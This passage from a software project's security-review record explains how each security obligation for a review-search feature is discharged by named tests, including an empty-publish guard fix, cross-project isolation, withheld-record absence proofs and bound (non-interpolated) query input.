Five of the six landed and each names the test that discharges it; the sixth is
**conditional and its condition is unmet**, which is a different state from owed
and says so. Paths are `packages/theurian-core/tests/`.

**The slice closed at round five under the fixed-round-budget ruling, with one
HIGH open and release-gating** (2026-09-11). CRITICAL was zero throughout;
[#636](https://github.com/theurian/theurian/issues/636) — the empty-publish guard
keying on read-time facts while the build held the publish-time listing that
decides them — was filed rather than fixed and was the first post-merge item. It
touched none of the discharges below: no arm of the two-corpora equality, the
triple, the flag, SEC-13 or the bound-input battery rests on that guard.

**That HIGH is discharged, so the 0.2.0 cut is no longer waiting on it**
([PR #637](https://github.com/theurian/theurian/pull/637)). The guard is keyed on
`at_the_publish` — the listing taken inside the write section — together with the
withholding outcome, and on nothing the read alone saw, which is what separates a
stale build from an operator's deletion: a build that read nothing while the
corpus is there at the publish refuses instead of emptying a store a landing had
just filled, and a corpus emptied whole inside another build's window publishes
the empty store instead of being refused while the store goes on serving records
whose files are gone. Both faces are driven through the shipped CLI by
`integration/test_review_build_empty_publish.py::test_a_build_that_read_nothing_refuses_rather_than_emptying_a_store_a_landing_just_filled`
and
`::test_a_corpus_an_operator_emptied_inside_the_window_is_published_rather_than_refused`,
which hold the read-to-publish window open with a barrier at the read seam and
assert what the read returned rather than relying on a race; the two-process
reproduction that filed the issue is #636's own and is not re-run there, which
that module states as its cost. The rows nothing else reached are
`integration/test_review_search_builder.py::test_a_build_that_read_nothing_while_a_landing_filled_the_corpus_refuses`
and
`::test_a_build_that_kept_none_of_what_it_read_publishes_when_the_corpus_is_gone`,
the withholding arm is
`::test_a_build_that_withheld_everything_publishes_whether_the_files_are_there_or_not`
with `::test_an_all_withheld_build_and_a_purpose_emptied_corpus_are_one_observable`.
**That pairing's "one observable" is three named ones and not every observable**,
so this record states the bound rather than the phrase: what an all-withheld
build and a build whose corpus is **gone at the publish** may not differ in is
whether the build raises, what the store holds, and what the report publishes —
every key of it but `withheld`. **The axis is the listing and not an operator's
intent**, which is the axis the guard reads: a corpus still there while the read
found nothing is the *refusing* input, and whether it never held the records or
somebody had just emptied it is not something `entries` can say. The case
standing on that row is
`integration/test_review_build_empty_publish.py::test_a_build_over_an_emptied_corpus_a_writer_landed_into_refuses_and_leaves_the_store`.

**Duration is outside that claim and was measured, not argued away**: the
all-withheld build parses every evidence file and a corpus that is gone has
nothing to parse, so the two differ in duration. **Two figures were taken in
round one, and they are two instruments rather than two points on one curve.**
**1.75× at 60 records** is wall-clock over the shipped CLI, where a
process-startup floor of roughly 27 ms sits in both numerator and denominator and
dilutes the ratio (security review's instrument); **29.8× at 200 records** is the
builder method driven directly, with no process to start (adversarial review's
harness). Neither number extrapolates to the other's instrument, and no curve is
claimed here. It is not a channel: the only parties that can time this build are
the ones that ran `theurian review build` or `theurian review ingest` in their
own working tree — both reach it through `review_commands.rebuild_search_store` —
and either can read `.theurian/review/` directly, while no MCP tool reaches the
build at all (`review.search` reads the store a build produced). What would
re-grade it is a caller able to provoke a build without reading the corpus, and
none exists.
The key itself is pinned from both sides by
`unit/test_review_search_builder_claims.py::test_the_empty_publish_guard_is_keyed_on_the_publish_time_capture`
and `::test_the_build_records_the_decision_its_guard_makes`.

- **Landed in slice 3 — every author-controlled field carries the SEC-15 triple,
  bound by import.**
  `integration/test_review_search_tool.py::test_every_served_record_carries_the_imported_safety_triple`
  compares a served row against `theurian.mcp.results.SAFETY` itself rather than
  against three re-spelled literals, with
  `::test_the_triple_assertion_reddens_on_a_re_spelled_drifted_triple` as the
  companion that proves the check can fail and
  `::test_the_shaper_follows_the_imported_object_and_not_three_typed_literals`
  holding the shaper to the imported object. The population is decision 3's field
  table:
  `::test_every_author_controlled_field_is_either_served_under_the_triple_or_not_served`
  is what reddens for a field added there without a disposition, with
  `::test_the_corpus_really_plants_each_unserved_field` keeping it from passing
  over fields no fixture carries, and
  `unit/test_schemas.py::test_the_published_review_record_fields_are_the_ones_the_shaper_classifies`
  and `::test_the_published_review_record_safety_triple_is_the_one_the_code_attaches`
  hold the published schema to the same classification.
- **Landed in slice 3 — the two-corpora equality, at both layers.** At the store:
  `integration/test_review_search_absence_proof.py::test_every_query_in_the_battery_answers_identically_over_the_two_corpora`,
  with
  `::test_no_generated_query_separates_a_withholding_store_from_one_that_never_held_the_records`
  as the generated-input arm. At the tool, which is the layer a caller actually
  reaches:
  `integration/test_review_search_tool_absence_proof.py::test_every_query_in_the_battery_answers_identically_over_the_two_corpora`,
  with `integration/test_review_search_tool_absence_proof.py::test_the_battery_really_reaches_the_withheld_records` and
  `::test_the_control_serves_the_withheld_records_through_the_very_same_tool`
  keeping the equality from being satisfied by a battery that reaches nothing, and
  `::test_no_generated_request_separates_the_two_corpora_at_the_tool`. Three
  channels beyond the field values are held separately, because "every published
  field" does not cover them:
  `::test_a_withheld_record_never_costs_a_visible_one_its_slot_in_the_response`
  (displacement), `::test_the_page_boundary_bit_does_not_move_with_a_withheld_record`
  (`truncated`), and `::test_both_published_copies_of_one_response_carry_the_same_payload`
  — which exists because the SDK sends the payload twice and a comparison that
  read only one copy was comparing `None` to `None`.
- **Conditional, and the condition is unmet — a ranked surface over review
  evidence ranks the T-17a-purged population, if one is built.** None is built:
  this slice's read has no score, no term weight and no collection statistic, so
  there is no build-time statistic for a withheld row to price, and that absence
  is structural rather than asserted —
  `integration/test_review_search_absence_proof.py::test_the_store_schema_carries_no_full_text_index_for_a_withheld_row_to_price`
  recomputes it from the store's own schema, with
  `::test_no_trace_of_a_withheld_record_survives_in_any_table_or_any_byte_of_the_store`
  holding the physical absence the argument rests on. The item stays on this list
  for whoever builds a ranked surface; it is not discharged, because a filter does
  not clean FTS5 collection statistics and nothing here proves it would.
- **Landed in slice 3 — the capability flag and its scope field.**
  `integration/test_mcp_tools.py::test_capabilities_report_what_is_and_is_not_built`
  holds both values together,
  `::test_the_capability_block_holds_exactly_the_flags_that_are_pinned` and
  `::test_the_system_capabilities_response_holds_exactly_the_keys_that_are_pinned`
  are the two equality pins the slice had to move to land the flag, and the wire
  half is
  `integration/test_wire_contract.py::test_a_real_capabilities_response_validates_against_its_published_schema`
  with `::test_the_capabilities_conformance_check_can_fail`. The response schema
  it validates against is new in this slice. (This bullet cited the flag-value
  assertion by line number, `:1980`; the line has moved, and the pins are named
  here instead — see *Demoted populations*.)
- **Landed in slice 3 — SEC-13 cross-project isolation over review evidence.**
  `integration/test_review_search_tool.py::test_a_review_search_for_one_project_cannot_observe_the_other`.
  The refusals are held to the same standard, since a message that varied with a
  project's contents would be the same leak one layer over:
  `::test_a_bad_filter_is_refused_the_same_way_whether_or_not_the_project_resolves`,
  `integration/test_review_search_tool_absence_proof.py::test_an_empty_corpus_refuses_like_a_full_one_and_serves_a_well_formed_query`,
  and the provenance arm
  `integration/test_review_search_tool.py::test_a_store_this_installation_did_not_build_is_refused_in_the_words_a_missing_one_gets`.
- **Landed in slice 3 — `review.search` query input is bound, not interpolated.**
  `integration/test_review_search_bound_input.py::test_a_sql_statement_in_a_filter_is_a_value_and_alters_nothing`
  and `::test_a_wildcard_in_a_structural_filter_is_a_character_and_not_a_pattern`
  hold the binding;
  `::test_operator_shaped_search_text_selects_only_the_record_that_spells_it`
  holds operator syntax as text rather than as query structure — the ADR wrote
  that as FTS5 syntax, and the surface that shipped is a `LIKE` with no query
  language at all, so what is driven is the operator vocabulary a caller would
  reach for against either; and
  `::test_every_text_field_of_a_query_refuses_a_value_sqlite_cannot_be_handed`
  holds the two byte shapes that cannot cross the boundary. At the tool:
  `integration/test_review_search_tool.py::test_operator_syntax_in_the_query_arrives_at_the_store_as_text`.
